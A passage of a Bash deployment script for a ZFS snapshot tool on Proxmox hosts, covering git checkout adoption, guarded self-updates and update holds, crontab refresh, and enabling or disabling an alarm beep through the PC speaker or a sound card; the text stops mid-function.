# pregit_checkout <dir> <url> <backup dir> [account]
#
# Turns a non-empty directory of plain scripts (an earlier manual copy, no
# .git) into the checkout of <url>'s main. The fetch comes first, so the move
# is computed, not guessed: every top-level entry of the checkout that already
# exists in <dir> goes to <backup dir>, everything else (configs, logs) stays
# where it is. The old code moved three named scripts and the checkout died on
# any other collision ("untracked working tree files would be overwritten"),
# half-way through a join (install test, 2026-11-05). A failed init or fetch
# removes only the .git it created: <dir> is left as it was. With [account]
# the git commands run as that account.
pregit_checkout() {
    local dir="$1" url="$2" bk="$3" acct="${4:-}" tops name moved=0
    _pg() { if [ -n "$acct" ]; then su "$acct" -c "$1"; else bash -c "$1"; fi; }
    if ! _pg "cd '$dir' && git init -q && git remote add origin '$url' && git fetch -q origin"; then
        rm -rf "$dir/.git"
        die "git init/fetch failed in $dir -- nothing was moved; its files are as they were"
    fi
    tops=$(_pg "git -C '$dir' ls-tree --name-only origin/main") \
        || { rm -rf "$dir/.git"; die "could not list origin/main in $dir -- nothing was moved"; }
    mkdir -p "$bk"
    while IFS= read -r name; do
        [ -n "$name" ] || continue
        if [ -e "$dir/$name" ] || [ -L "$dir/$name" ]; then
            mv "$dir/$name" "$bk/" || die "could not move $dir/$name to $bk"
            log "  moved $name -> $bk/ (the checkout has its own)"
            moved=$((moved + 1))
        fi
    done <<< "$tops"
    [ "$moved" -gt 0 ] || rmdir "$bk" 2>/dev/null
    [ -z "$acct" ] || [ ! -d "$bk" ] || chown -R "$acct:$acct" "$bk"
    _pg "git -C '$dir' checkout -q -b main --track origin/main" \
        || die "git checkout failed in $dir -- the entries moved aside are in $bk"
    [ ! -d "$bk" ] || {
        log "Diff against the moved entries (differences are the old copy's own edits):"
        diff -rq "$bk" "$dir" 2>&1 | grep -v "^Only in $dir" || true
    }
}

# REPUBLISHED RELEASE HISTORY, the deploy-time half (owner 2026-11-15, the repository
# split). do_self_update moves root's checkout; this moves the checkouts deploy.sh itself
# pulls -- Phase 2 (root) and Phase 8d (the delegated account) -- by the same rule: a
# fast-forward, or, when the fetched main shares no commit with HEAD, carries the
# identical tree and the checkout is clean, a reset to it. Root's hourly apply re-runs
# this deploy, so the account's checkout is re-pointed in the same hour as root's.
# Every other history still fails, into explain_pull_failure as before.
pull_or_adopt() {   # <repo dir> [account] -> 0 pulled or adopted, non-zero otherwise
    local d="$1" u="${2:-}" script
    script="cd '$d' || exit 1
git fetch -q origin main || exit 1
if git merge-base HEAD FETCH_HEAD >/dev/null 2>&1; then git merge --ff-only FETCH_HEAD; exit \$?; fi
[ -z \"\$(git status --porcelain)\" ] || exit 1
[ \"\$(git rev-parse 'HEAD^{tree}')\" = \"\$(git rev-parse 'FETCH_HEAD^{tree}')\" ] || exit 1
old=\$(git rev-parse --short HEAD)
git reset -q --hard FETCH_HEAD || exit 1
echo \"adopted the republished release history at $d: \$old -> \$(git rev-parse --short HEAD), the same files\""
    if [ -n "$u" ]; then su "$u" -s /bin/sh -c "$script"; else sh -c "$script"; fi
}

explain_pull_failure() {   # <repo dir> [account]
    local dir="$1" as="${2:-}" g dirty ahead
    if [ -n "$as" ]; then g="su $as -c"; else g="bash -c"; fi
    dirty=$($g "git -C '$dir' status --porcelain" 2>/dev/null | head -3)
    ahead=$($g "git -C '$dir' log --oneline origin/main..HEAD" 2>/dev/null | head -3)
    warn "git pull --ff-only failed in $dir. What this run could actually see:"
    if [ -n "$dirty" ]; then
        warn "  LOCAL MODIFICATIONS -- --ff-only refuses to overwrite them:"
        printf '%s\n' "$dirty" | while IFS= read -r l; do warn "    $l"; done
        die "resolve those manually (git -C $dir status), then re-run"
    fi
    if [ -n "$ahead" ]; then
        warn "  the checkout HAS COMMITS origin/main does not -- this one really is diverged:"
        printf '%s\n' "$ahead" | while IFS= read -r l; do warn "    $l"; done
        die "resolve manually (git -C $dir log origin/main..HEAD), then re-run"
    fi
    warn "  the checkout is clean and has nothing of its own, so this is NOT a divergence."
    warn "  That leaves the fetch itself: network, DNS or GitHub. Check with:"
    warn "    git -C $dir pull --ff-only origin main"
    die "not retried automatically -- a deployment that pulls on a flaky link is worse than one that stops"
}

write_state_file() {
    local dst="$1" content="$2" tmp
    if [ -L "$dst" ]; then
        warn "$dst is a symlink -- refusing to write through it. Remove it manually: ls -la $dst"
        return 1
    fi
    tmp=$(mktemp "$UPDATE_STATE_DIR/.tmp.XXXXXX" 2>/dev/null) || { warn "mktemp in $UPDATE_STATE_DIR failed"; return 1; }
    if ! printf '%s\n' "$content" > "$tmp" 2>/dev/null; then
        warn "write to $tmp failed"; rm -f "$tmp"; return 1
    fi
    if ! mv -f "$tmp" "$dst" 2>/dev/null; then
        warn "rename $tmp -> $dst failed"; rm -f "$tmp"; return 1
    fi
    return 0
}

# Companion read: refuses a symlinked source instead of following it (a plain
# `cat` would happily print whatever the link points at).
read_state_file() {
    local src="$1"
    if [ -L "$src" ]; then
        warn "$src is a symlink -- refusing to read through it. Remove it manually: ls -la $src"
        return 1
    fi
    [ -f "$src" ] || return 1
    cat "$src" 2>/dev/null
}

# `rm -f` on a symlink only ever removes the link entry, never its target --
# so this is not a symlink-following hazard the way read/write are. It still
# refuses, on purpose: a state file that has been swapped for a symlink is
# evidence of tampering, and papering over it by silently removing the link
# would hide that from the operator.
remove_state_file() {
    local dst="$1"
    if [ -L "$dst" ]; then
        warn "$dst is a symlink, not the state file this script wrote -- refusing to remove it automatically. Inspect and remove manually: ls -la $dst"
        return 1
    fi
    [ -e "$dst" ] || return 0
    rm -f "$dst" 2>/dev/null
}

# REV-20260730-001 F2, bootstrap-fallback copy (see update-control.sh for the
# primary one, used once the wrapper is deployed). No self-path chmod step
# here on purpose: $0 in this fallback path is deploy.sh itself, which the
# whole fleet also uses for the full deployment sequence, not just updates --
# disabling it entirely would be a bigger hammer than the situation calls for.
emergency_disable() {
    local reason="$1"
    if write_state_file "$UPDATE_HOLD_FILE" "$reason"; then
        sync_hold_marker
        return 0
    fi
    warn "could not write the update hold at $UPDATE_HOLD_FILE -- attempting an emergency circuit breaker instead"
    if crontab -l 2>/dev/null | grep -vF "$REPO_DIR/deploy.sh --self-update" | crontab - 2>/dev/null; then
        warn "removed the hourly cron line invoking $REPO_DIR/deploy.sh --self-update as a last-resort circuit breaker -- re-add it manually once $UPDATE_STATE_DIR is fixed"
        return 0
    fi
    warn "CRITICAL: could not write a hold, could not remove the cron line -- $UPDATE_STATE_DIR needs immediate manual attention or this host will keep retrying hourly"
    return 1
}

# PUNKT C (owner 2026-11-03: publish to the lab first, release production on consent). The
# hold above is root's: $UPDATE_STATE_DIR is root-private, so a delegated account's own hourly
# `git pull` cannot see it and pulled anyway -- root held on one revision, the account on
# another. This world-readable copy of "held" is what the account's cron line checks
# (deploy.sh Phase 8e). Derived state, never a second source of truth: every path that
# writes or removes the hold calls this, and so does every hourly run.
UPDATE_HOLD_MARKER="${UPDATE_HOLD_MARKER:-/etc/zfs-snapshot-all/update-hold}"
sync_hold_marker() {
    if [ -e "$UPDATE_HOLD_FILE" ] || [ -L "$UPDATE_HOLD_FILE" ]; then
        [ -e "$UPDATE_HOLD_MARKER" ] && return 0
        mkdir -p "${UPDATE_HOLD_MARKER%/*}" 2>/dev/null
        if printf 'root updates are HELD (%s) -- delegated accounts do not pull either\n' "$UPDATE_HOLD_FILE" > "$UPDATE_HOLD_MARKER" 2>/dev/null; then
            chmod 0644 "$UPDATE_HOLD_MARKER" 2>/dev/null || :
        else
            warn "could not write $UPDATE_HOLD_MARKER -- the delegated accounts' hourly pull is NOT held"
            return 1
        fi
    elif [ -e "$UPDATE_HOLD_MARKER" ] || [ -L "$UPDATE_HOLD_MARKER" ]; then
        rm -f "$UPDATE_HOLD_MARKER" 2>/dev/null \
            || { warn "could not remove $UPDATE_HOLD_MARKER -- the delegated accounts stay held"; return 1; }
    fi
    return 0
}

do_hold_updates() {
    ensure_update_state_dir || die "$UPDATE_STATE_DIR is not safe to use as update-control state -- see above"
    [ -L "$UPDATE_HOLD_FILE" ] && die "$UPDATE_HOLD_FILE is a symlink -- refusing to touch it. Resolve manually: ls -la $UPDATE_HOLD_FILE"
    if [ -e "$UPDATE_HOLD_FILE" ]; then
        log "updates are already HELD ($(read_state_file "$UPDATE_HOLD_FILE"))"
    else
        write_state_file "$UPDATE_HOLD_FILE" "held by hand on $(date '+%Y-%m-%d %H:%M:%S')" \
            || die "could not write the update hold at $UPDATE_HOLD_FILE"
        log "automatic updates are now HELD (root and the delegated accounts)"
    fi
    sync_hold_marker || return 1
    log "release with: bash $REPO_DIR/deploy.sh --resume-updates"
    return 0
}

# REV-20261214-B16: --enable-beep / --disable-beep. The PC speaker module pcspkr is
# blacklisted on Proxmox VE (blacklist.conf), yet an explicit `modprobe pcspkr` loads
# it, and a file in modules-load.d makes systemd load it by name at every boot.
# Paths are overridable for the tests: MODULES_LOAD_DIR, BEEP_SYS.
BEEP_HEADER='# zfs-snapshot-all: the PC speaker for rotate_beep (deploy.sh --enable-beep)'
beep_file_path() { printf '%s' "${MODULES_LOAD_DIR:-/etc/modules-load.d}/zfs-snapshot-all-beep.conf"; }
beep_present() { grep -qsx 'PC Speaker' "${BEEP_SYS:-/sys/class/input}"/*/name; }
# Ours = a plain file (not a symlink) carrying our header line.
beep_file_ours() {
    [ -f "$1" ] && [ ! -L "$1" ] && grep -qxF -- "$BEEP_HEADER" "$1" 2>/dev/null
}
# REV-20261214-B17: a sound card whose codec drives the internal speaker ("[Fixed] Speaker at
# Int"): on such a board (HP EliteDesk, a production host) pcspkr is silent and the codec is loud. The
# monitor plays through it (zfs-media-gate.sh); here: alsa-utils, the mixer at 100% unmuted and
# kept for the boot (alsactl store), the mixer before saved once for --disable-beep.
# BEEP_ASOUND, BEEP_MIXER_SAVE: tests.
beep_card() {
    local c
    for c in "${BEEP_ASOUND:-/proc/asound}"/card[0-9]*; do
        grep -qsF '[Fixed] Speaker at Int' "$c"/codec#* && { printf '%s' "${c##*/card}"; return 0; }
    done
    return 1
}
beep_mixer_save() { printf '%s' "${BEEP_MIXER_SAVE:-/etc/zfs-snapshot-all/beep-mixer-before.state}"; }
beep_alsa_tools() { command -v amixer >/dev/null 2>&1 && command -v alsactl >/dev/null 2>&1 && command -v aplay >/dev/null 2>&1; }
# REV-20261214-B19: on two production bullseye hosts (2026-12-14) the security archive answered
# 404 for libatopology2's update, so the install failed. Then: the package lists refreshed and once
# more; then the release's own packages (-t <VERSION_CODENAME>, read from os-release as text): the
# library at the release's version instead of the security update that cannot be fetched -- said
# with a warning. No codename: no guess, the refusal stands. Nothing else is changed before it.
beep_install_alsa() {
    local o c
    o="$(DEBIAN_FRONTEND=noninteractive apt-get install -y alsa-utils 2>&1)" && return 0
    log "apt-get install alsa-utils failed ($(printf '%s' "$o" | tail -1)) -- refreshing the package lists, trying again"
    # a repository that refuses (pve-enterprise without a subscription: 401) makes update nonzero;
    # the others are still refreshed, so its rc decides nothing
    DEBIAN_FRONTEND=noninteractive apt-get update >/dev/null 2>&1
    o="$(DEBIAN_FRONTEND=noninteractive apt-get install -y alsa-utils 2>&1)" && return 0
    c="$(sed -n 's/^VERSION_CODENAME=//p' "${BEEP_OS_RELEASE:-/etc/os-release}" 2>/dev/null | head -1 | tr -d '"')"
    case "$c" in
        ''|*[!a-z]*) ;;
        *)
            warn "apt-get install alsa-utils failed again ($(printf '%s' "$o" | tail -1)) -- trying the '$c' release's own packages (-t $c)"
            if o="$(DEBIAN_FRONTEND=noninteractive apt-get install -y -t "$c" alsa-utils 2>&1)"; then
                warn "alsa-utils installed from the '$c' release itself (-t $c): a library whose security update could not be fetched is at the release's version"
                return 0
            fi ;;
    esac
    die "apt-get install alsa-utils failed: $(printf '%s' "$o" | tail -1) -- install alsa-utils by hand and run again"
}
# Twin of zfs-media-gate.sh beep_pcm: three 0.3 s tones of 1 kHz, 48 kHz mono S16_LE.
beep_pcm() {
    perl -e '$r = 48000; for (1 .. 3) { print pack("s<*", map { int(32000 * sin(6.2831853 * 1000 * $_ / $r)) } 0 .. 14399), pack("s<*", (0) x 9600) }'
}
# REV-20261214-B17 r2: the save is two files -- the mixer ($s) and the id of the card it came from
# ($s.card, e.g. PCH): the restore goes to that card, never to a guessed number. Both present and
# non-empty = ok; one of them alone or empty = partial (an earlier save broke): never reused.
beep_save_state() {
    local s
    s="$(beep_mixer_save)"
    if [ ! -e "$s" ] && [ ! -e "$s.card" ]; then echo none
    elif [ -s "$s" ] && [ -s "$s.card" ]; then echo ok
    else echo partial; fi
}
beep_card_id() { local i; i="$(head -1 "${BEEP_ASOUND:-/proc/asound}/card$1/id" 2>/dev/null)"; [ -n "$i" ] && printf '%s' "$i"; }
# REV-20261215-B22 F1: the mixer of <card> as it is now. rc 0 = Master and Speaker, where the card
# has them, play: every Playback line with a level is above 0% and none says [off]. rc 1 and the
# reason on stdout otherwise -- also when neither control can be read (UNVERIFIED, never "ready").
beep_mixer_ready() {   # <card>
    local c o lines read=0 bad=""
    for c in Master Speaker; do
        o="$(amixer -c "$1" sget "$c" 2>/dev/null)" || continue
        lines="$(printf '%s\n' "$o" | grep 'Playback' | grep '\[[0-9]*%\]')"
        [ -n "$lines" ] || continue
        read=1
        case "$lines" in *'[off]'*|*'[0%]'*)
            bad="${bad:+$bad, }$c muted or at 0%" ;;
        esac
    done
    [ "$read" = 1 ] || { echo "mixer UNVERIFIED: neither Master nor Speaker could be read (amixer -c $1)"; return 1; }
    [ -z "$bad" ] || { echo "mixer: $bad (deploy.sh --enable-beep --yes sets them)"; return 1; }
    return 0
}
# Preflight for --yes, before anything changes (REV-20261214-B17 r2 F2): refusals first.
beep_card_preflight() {   # <card>
    [ "$(beep_save_state)" = partial ] \
        && die "$(beep_mixer_save) is incomplete (no card id, or empty: an earlier save broke) -- check it and remove it by hand"
    beep_card_id "$1" >/dev/null || die "cannot read the id of sound card $1 (${BEEP_ASOUND:-/proc/asound}/card$1/id)"
    # REV-20261215-B22 F1 (B17 note): the save is the only copy of another card's mixer -- never
    # kept as if it were this card's, never overwritten (add-replica now runs this unattended).
    if [ "$(beep_save_state)" = ok ] && [ "$(head -1 "$(beep_mixer_save).card")" != "$(beep_card_id "$1")" ]; then
        die "$(beep_mixer_save) holds the mixer of sound card '$(head -1 "$(beep_mixer_save).card")', not of '$(beep_card_id "$1")' (card $1) -- nothing changed; restore it there (--disable-beep) or remove it by hand"
    fi
    return 0
}
beep_enable_card() {   # <card>
    local n="$1" s o id
    s="$(beep_mixer_save)"
    id="$(beep_card_id "$n")"
    if ! beep_alsa_tools; then
        beep_install_alsa
        beep_alsa_tools || die "alsa-utils installed, yet amixer/alsactl/aplay are not in PATH -- install alsa-utils by hand and run again"
        log "installed alsa-utils"
    fi
    if [ "$(beep_save_state)" = ok ]; then
        log "kept $s (the mixer before --enable-beep, card $(head -1 "$s.card"))"
    else
        mkdir -p "$(dirname "$s")" || die "could not create $(dirname "$s")"
        alsactl -f "$s" store "$n" >/dev/null 2>&1 && [ -s "$s" ] \
            || { rm -f "$s" "$s.card"; die "could not save the mixer of sound card $n to $s -- nothing changed"; }
        printf '%s\n' "$id" > "$s.card" || { rm -f "$s" "$s.card"; die "could not write $s.card -- nothing changed"; }
        log "saved the mixer of sound card $n ($id) to $s"
    fi
    amixer -c "$n" -q sset Master 100% unmute >/dev/null 2>&1 || warn "sound card $n: no Master control to set"
    amixer -c "$n" -q sset Speaker 100% unmute >/dev/null 2>&1 || warn "sound card $n: no Speaker control to set"
    alsactl store "$n" >/dev/null 2>&1 || warn "could not store the mixer of sound card $n -- it may be muted again after a reboot"
    if beep_pcm | timeout 10 aplay -q -D "plughw:$n,0" -f S16_LE -r 48000 -c 1 >/dev/null 2>&1; then
        log "played the beep on sound card $n (3 x 1 kHz) -- whoever stands by the server should have heard it"
    else
        warn "could not play the beep on sound card $n (aplay failed)"
    fi
}

# #R1 (a production host 2026-12-15): add-replica --rotate-beep installed a beep the host could
# not make (no aplay, pcspkr not kept for the boot) and nothing said so until the first alarm.
# Read only: rc 0 = what --enable-beep sets up is there; rc 1 = one line per thing missing.
do_beep_status() {
    local f want card miss=""
    f="$(beep_file_path)"
    want="$(printf '%s\npcspkr\n' "$BEEP_HEADER")"
    card="$(beep_card)" || card=""
    if [ -n "$card" ]; then
        if ! beep_alsa_tools; then
            miss="${miss}sound card $card: alsa-utils missing (amixer, alsactl, aplay)\n"
        else
            # REV-20261215-B22 F1: what plays is the mixer NOW, not the save of it.
            local why; why="$(beep_mixer_ready "$card")" || miss="${miss}sound card $card: $why\n"
        fi
        case "$(beep_save_state)" in
            ok) [ "$(head -1 "$(beep_mixer_save).card" 2>/dev/null)" = "$(beep_card_id "$card")" ] \
                    || miss="${miss}sound card $card: the saved mixer ($(beep_mixer_save)) belongs to card '$(head -1 "$(beep_mixer_save).card" 2>/dev/null)', not '$(beep_card_id "$card")'\n" ;;
            *) miss="${miss}sound card $card: its mixer was never set up by --enable-beep\n" ;;
        esac
    fi
    if [ ! -e "$f" ] || [ -L "$f" ] || [ "$(cat "$f" 2>/dev/null)" != "$want" ]; then
        miss="${miss}$f: absent or not ours (pcspkr not loaded at boot)\n"
    fi
    [ -n "$card" ] || beep_present || miss="${miss}PC speaker: not present now, and no sound card with an internal speaker\n"
    if [ -n "$miss" ]; then printf '%b' "$miss"; return 1; fi
    echo "the beep is set up on this host"
    return 0
}
do_enable_beep() {
    local f want have mp card
    f="$(beep_file_path)"
    [ "$(id -u)" -eq 0 ] || die "--enable-beep must run as root on this machine"
    want="$(printf '%s\npcspkr\n' "$BEEP_HEADER")"
    card="$(beep_card)" || card=""
    if [ "$UNINSTALL_YES" -ne 1 ]; then
        log "PLAN (--enable-beep) on $(hostname):"
        if [ -n "$card" ]; then
            log "  sound card $card: has an internal speaker"
            beep_alsa_tools || log "  --yes would: apt-get install -y alsa-utils (amixer, alsactl, aplay)"
            case "$(beep_save_state)" in
                ok) log "  mixer before: already saved in $(beep_mixer_save) (kept)" ;;
                partial) log "  mixer before: $(beep_mixer_save) is INCOMPLETE -- --yes would refuse; check it and remove it by hand" ;;
                *) log "  --yes would: save the mixer of sound card $card to $(beep_mixer_save) (for --disable-beep)" ;;
            esac
            log "  --yes would: set Master and Speaker to 100% unmuted, alsactl store (kept at boot)"
            log "  --yes would: play the beep once (3 x 1 kHz)"
        else
            log "  no sound card with an internal speaker (PC speaker only)"
        fi
        if beep_present; then log "  PC speaker: present now"; else log "  PC speaker: not present now"; fi
        if [ -e "$f" ] || [ -L "$f" ]; then log "  file $f: exists"; else log "  file $f: absent"; fi
        log "  --yes would: write $f (pcspkr loaded at every boot)"
        log "  --yes would: modprobe pcspkr now"
        log "run again with --yes to do it"
        return 0
    fi
    # REV-20261214-B17 r2 F2: every refusal before the first change (install, mixer, sound, file).
    [ -L "$f" ] && die "$f is a symlink -- refusing to touch it"
    if [ -e "$f" ] && ! beep_file_ours "$f"; then
        die "$f exists and is not ours (no '$BEEP_HEADER' line) -- refusing to overwrite it"
    fi
    [ -z "$card" ] || beep_card_preflight "$card"
    if [ -n "$card" ]; then beep_enable_card "$card"; else log "no sound card with an internal speaker (PC speaker only)"; fi
    have=""
    [ -e "$f" ] && have="$(cat "$f")"
    if [ "$have" = "$want" ]; then
        log "$f: already there"
    else
        mkdir -p "$(dirname "$f")" || die "could not create $(dirname "$f")"
        printf '%s\n' "$want" > "$f" || die "could not write $f"
        log "wrote $f (pcspkr loaded at every boot)"
    fi
    mp="$(modprobe pcspkr 2>&1)" || die "modprobe pcspkr failed: $mp (the file $f stays)"
    if beep_present; then
        log "PC speaker: present"
    else
        warn "PC speaker: NOT present after modprobe -- this host may have no speaker"
    fi
    return 0
}

do_disable_beep() {
    local f
    f="$(beep_file_path)"
    [ "$(id -u)" -eq 0 ] || die "--disable-beep must run as root on this machine"
    # Refusals first (REV-20261214-B17 r2 F2), then the mixer, then the file.
    [ -L "$f" ] && die "$f is a symlink -- refusing to touch it"
    if [ -e "$f" ] && ! beep_file_ours "$f"; then
        die "$f exists but is not ours (no '$BEEP_HEADER' line) -- refusing to touch it"
    fi
    # REV-20261214-B17 r2 F1: the mixer saved by --enable-beep goes back to the card it came from
    # (its id), restored AND stored for the boot before the save is removed; any failure keeps the
    # save -- the only copy of the mixer before -- and returns nonzero. alsa-utils stays installed.
    local s id st
    s="$(beep_mixer_save)"
    # the state inline (beep_save_state's rule): this function must not lose the save even alone
    if [ ! -e "$s" ] && [ ! -e "$s.card" ]; then st=none
    elif [ -s "$s" ] && [ -s "$s.card" ]; then st=ok
    else st=partial; fi
    case "$st" in
        partial)
            warn "$s is incomplete (no card id, or empty) -- kept, nothing restored; restore by hand: alsactl -f $s restore <card>"
            return 1 ;;
        ok)
            id="$(head -1 "$s.card")"
            command -v alsactl >/dev/null 2>&1 \
                || { warn "no alsactl -- $s kept; install alsa-utils and run --disable-beep again"; return 1; }
            alsactl -f "$s" restore "$id" >/dev/null 2>&1 \
                || { warn "could not restore the mixer of sound card $id from $s -- kept; restore by hand: alsactl -f $s restore $id"; return 1; }
            alsactl store "$id" >/dev/null 2>&1 \
                || { warn "restored the mixer of sound card $id, but could not store it for the boot -- $s kept; run: alsactl store $id, then --disable-beep again"; return 1; }
            rm -f "$s" "$s.card"
            log "restored the mixer of sound card $id from $s (removed)" ;;
    esac
    if [ -e "$f" ]; then
        rm -f "$f" || die "could not remove $f"
        log "removed $f"
    else
        log "no $f -- nothing to remove"
    fi
    rmmod pcspkr 2>/dev/null || true
    if beep_present; then
        log "PC speaker: still present (the module is still loaded, or another driver provides it)"
    else
        log "PC speaker: not present"
    fi
    return 0
}

# The ultimate fallback if this script itself is what a bad update broke:
#   git -C <repo> reset --hard <sha>   and remove the cron line by hand.
# Everything below is convenience on top of that, which is why rollback stays
# two plain git commands rather than anything clever.
# Bootstrap-fallback twin of update-control.sh:apply_repo_to_host. Kept in sync
# deliberately -- see the UPDATE_STATE_DIR comment above for why the logic
# exists twice. This copy runs only before update-control.sh has been deployed,
# or if it has been removed.
#
# WHY IT EXISTS AT ALL: pulling the code is not deploying it. Measured on pve0
# and pve1, 2026-09-02 -- both checkouts on current main, both hosts still
# mailing alert-digest.sh v9. Four of the scripts a host RUNS are generated
# from heredocs in this file and installed into /root/scripts; they are not
# files in the repo, so a fast-forward cannot touch them.
#
# No recursion: a bare deploy.sh run does not self-update (do_self_update is
# reached only from --self-update and --resume-updates), so this nests exactly
# one level deep.
# Bootstrap-fallback twin of update-control.sh:refresh_crons (crontabs follow the release,
# REV-20261212-B13; the reason is written there).
refresh_crons() {   # <revision-8>
    [ -e "$UPDATE_STATE_DIR/no-auto-apply" ] && return 0
    # REV-20261213-B14 round 2 (Reviewer F1): the pending marker goes down FIRST, and the revision
    # is recorded only once it is down. A run killed anywhere from here leaves the marker or no
    # matching record -- both compare again at the next hourly run; only an ending removes it.
    if write_state_file "$CRON_REFRESH_PENDING" "$1"; then
        write_state_file "$CRON_REFRESH_REV" "$1" \
            || warn "could not record $CRON_REFRESH_REV -- the crontabs are compared again at the next hourly run"
    else
        warn "could not write $CRON_REFRESH_PENDING -- the revision is not recorded; the crontabs are compared again at the next hourly run"
    fi
    if [ ! -f "$REPO_DIR/zfs-backup.sh" ]; then
        remove_state_file "$CRON_REFRESH_PENDING" 2>/dev/null
        warn "$REPO_DIR/zfs-backup.sh is missing -- the crontabs were not compared with $1"
        return 0
    fi
    # A rollback to a release from before this verb: its zfs-backup.sh would answer "unknown
    # command" with rc 2, which reads as "pending" and would be retried every hour.
    if ! grep -q '^ *cron-refresh)' "$REPO_DIR/zfs-backup.sh"; then
        remove_state_file "$CRON_REFRESH_PENDING" 2>/dev/null
        log "crontabs: $1 has no cron-refresh -- not compared"
        return 0
    fi
    local rc
    # Bounded: a stuck lock must not hold the hourly update (60 s per lock and account inside).
    timeout 1800 bash "$REPO_DIR/zfs-backup.sh" cron-refresh --yes </dev/null > "$UPDATE_STATE_DIR/last-cron-refresh.log" 2>&1
    rc=$?
    case "$rc" in
        124) remove_state_file "$CRON_REFRESH_PENDING" 2>/dev/null
            warn "crontabs: the comparison with $1 did not finish within 30 minutes and was stopped (log: $UPDATE_STATE_DIR/last-cron-refresh.log)" ;;
        0)  remove_state_file "$CRON_REFRESH_PENDING" 2>/dev/null
            log "crontabs: every managed block is in $1's form (details: $UPDATE_STATE_DIR/last-cron-refresh.log)" ;;
        2|3)
            write_state_file "$CRON_REFRESH_PENDING" "$1" \
                || warn "could not record $CRON_REFRESH_PENDING -- an account's crontab is compared again only at the next release"
            log "crontabs: an account's checkout is not at $1 yet -- compared again at the next hourly run"
            [ "$rc" -eq 3 ] && warn "crontabs: not every block was rewritten at $1 -- the alarm mail says which (log: $UPDATE_STATE_DIR/last-cron-refresh.log)" ;;
        *)  remove_state_file "$CRON_REFRESH_PENDING" 2>/dev/null
            warn "crontabs: not every block was rewritten at $1 (cron-refresh rc=$rc) -- the alarm mail says which (log: $UPDATE_STATE_DIR/last-cron-refresh.log)" ;;
    esac
    return 0
}
apply_repo_to_host() {   # <what> <revision-8> -> 0 applied/skipped, 1 not applied
    local what="$1" rev="$2" rc cron_before cron_after stamp pre
    if [ -e "$UPDATE_STATE_DIR/no-auto-apply" ]; then
        log "$UPDATE_STATE_DIR/no-auto-apply present -- checkout is at $rev but the host was NOT re-deployed. Generated scripts (alert-digest.sh and friends) stay as they are."
        return 0
    fi
    if [ ! -f "$REPO_DIR/deploy.sh" ]; then
        warn "checkout is at $rev but $REPO_DIR/deploy.sh is missing -- the host is running whatever was installed before. Generated scripts are NOT updated."
        return 1
    fi
    # THE SAME DATASET LIST deploy.sh RECORDED LAST TIME IT GRANTED SOMETHING,
    # not deploy.sh's own hardcoded Proxmox default. Without this, a bare run
    # here always used "rpool/data rpool/ROOT/pve-1", which does not exist on a
    # host whose only pool is named something else -- measured on pve9, pve9b
    # and pve10 (pool 'hdd'), where Phase 8g ended FATAL on every hourly
    # self-update since the delegated-account migration, because nothing
    # remembered the --grant-datasets an operator had typed once by hand.
    # Absent file = old behaviour, unchanged.
    local -a extra_args=()
    if [ -e "$GRANT_DATASETS_FILE" ]; then
        local recorded
        recorded=$(read_state_file "$GRANT_DATASETS_FILE")
        [ -n "$recorded" ] && extra_args+=(--grant-datasets="$recorded")
    fi
    cron_before=$(crontab -l 2>/dev/null)
    bash "$REPO_DIR/deploy.sh" "${extra_args[@]}" </dev/null > "$UPDATE_STATE_DIR/last-apply.log" 2>&1
    rc=$?
    cron_after=$(crontab -l 2>/dev/null)
    if [ "$cron_before" != "$cron_after" ]; then
        stamp=$(date '+%Y%m%d-%H%M%S')
        pre="$UPDATE_STATE_DIR/crontab.pre-$stamp"
        if printf '%s\n' "$cron_before" > "$pre" 2>/dev/null; then
            warn "the root crontab CHANGED while applying $rev ($what). The pre-image is saved at $pre -- restore with: crontab $pre"
        else
            warn "the root crontab CHANGED while applying $rev ($what) AND the pre-image could not be saved to $pre -- compare against a backup manually before trusting this host's schedule"
        fi
    fi
    if [ "$rc" -ne 0 ]; then
        warn "deploy.sh exited $rc while applying $rev ($what) -- the checkout moved but the host may still be running the previous generated scripts. Full output: $UPDATE_STATE_DIR/last-apply.log"
        return 1
    fi
    log "applied $rev to the host (deploy.sh rc=0, output in $UPDATE_STATE_DIR/last-apply.log)"
    # The revision the host was last applied at, which the "already at" path compares (#228).
    # A failed write costs one more deploy.sh next hour, nothing else.
    write_state_file "$APPLIED_REV_FILE" "$(git -C "$REPO_DIR" rev-parse HEAD 2>/dev/null)" \
        || warn "could not record the applied revision at $APPLIED_REV_FILE -- the next run applies again"
    # After the record: a comparison stopped half way never makes the next hour run deploy.sh again.
    refresh_crons "$rev"
    return 0
}

do_self_update() {
    [ -d "$REPO_DIR/.git" ] || die "no git checkout at $REPO_DIR"
    ensure_update_state_dir || { warn "refusing to update: $UPDATE_STATE_DIR is not safe to use as update-control state"; return 1; }
    sync_hold_marker

    if [ -L "$UPDATE_HOLD_FILE" ]; then
        warn "$UPDATE_HOLD_FILE is a symlink -- treating update-control state as tampered with, refusing to update. Resolve manually: ls -la $UPDATE_HOLD_FILE"
        return 1
    fi
    if [ -e "$UPDATE_HOLD_FILE" ]; then
        log "updates are HELD ($(read_state_file "$UPDATE_HOLD_FILE")) -- not updating. Resume with: bash $REPO_DIR/deploy.sh --resume-updates"
        return 0
    fi
    if [ -L "$PREV_REV_FILE" ]; then
        warn "$PREV_REV_FILE is a symlink -- treating update-control state as tampered with, refusing to update. Resolve manually: ls -la $PREV_REV_FILE"
        return 1
    fi

    git -C "$REPO_DIR" fetch --quiet origin main 2>/dev/null         || { warn "fetch failed -- leaving $REPO_DIR on its current revision"; return 1; }

    local current target
    current=$(git -C "$REPO_DIR" rev-parse HEAD) || return 1
    target=$(git -C "$REPO_DIR" rev-parse FETCH_HEAD) || return 1

    # F3: a dirty worktree must not be fast-forwarded. `--ff-only` succeeds
    # even with an unrelated local edit in play, and the host then runs a mix
    # of the reviewed target revision and whatever that local edit was.
    local dirty
    dirty=$(git -C "$REPO_DIR" status --porcelain 2>&1)

    # The whole point of the F1 (REV-20260729-003) finding: a no-op run must
    # not consume the rollback point. Nothing changed, so nothing is recorded
    # -- and since nothing is recorded, a dirty tree here is worth a warning,
    # not a failure (acceptance criterion: report, don't overwrite state).
    if [ "$current" = "$target" ]; then
        [ -n "$dirty" ] && warn "$REPO_DIR has uncommitted changes -- nothing to update, but this is worth a look: git -C $REPO_DIR status"
        # #228: a revision the host was not applied at is applied again (see update-control.sh).
        if [ ! -e "$UPDATE_STATE_DIR/no-auto-apply" ] \
           && [ "$(read_state_file "$APPLIED_REV_FILE" 2>/dev/null)" != "$current" ]; then
            # REV-20261210-B02 F1: a re-apply runs deploy.sh as root, so it needs the same
            # clean tree as an update -- never a locally modified deploy.sh.
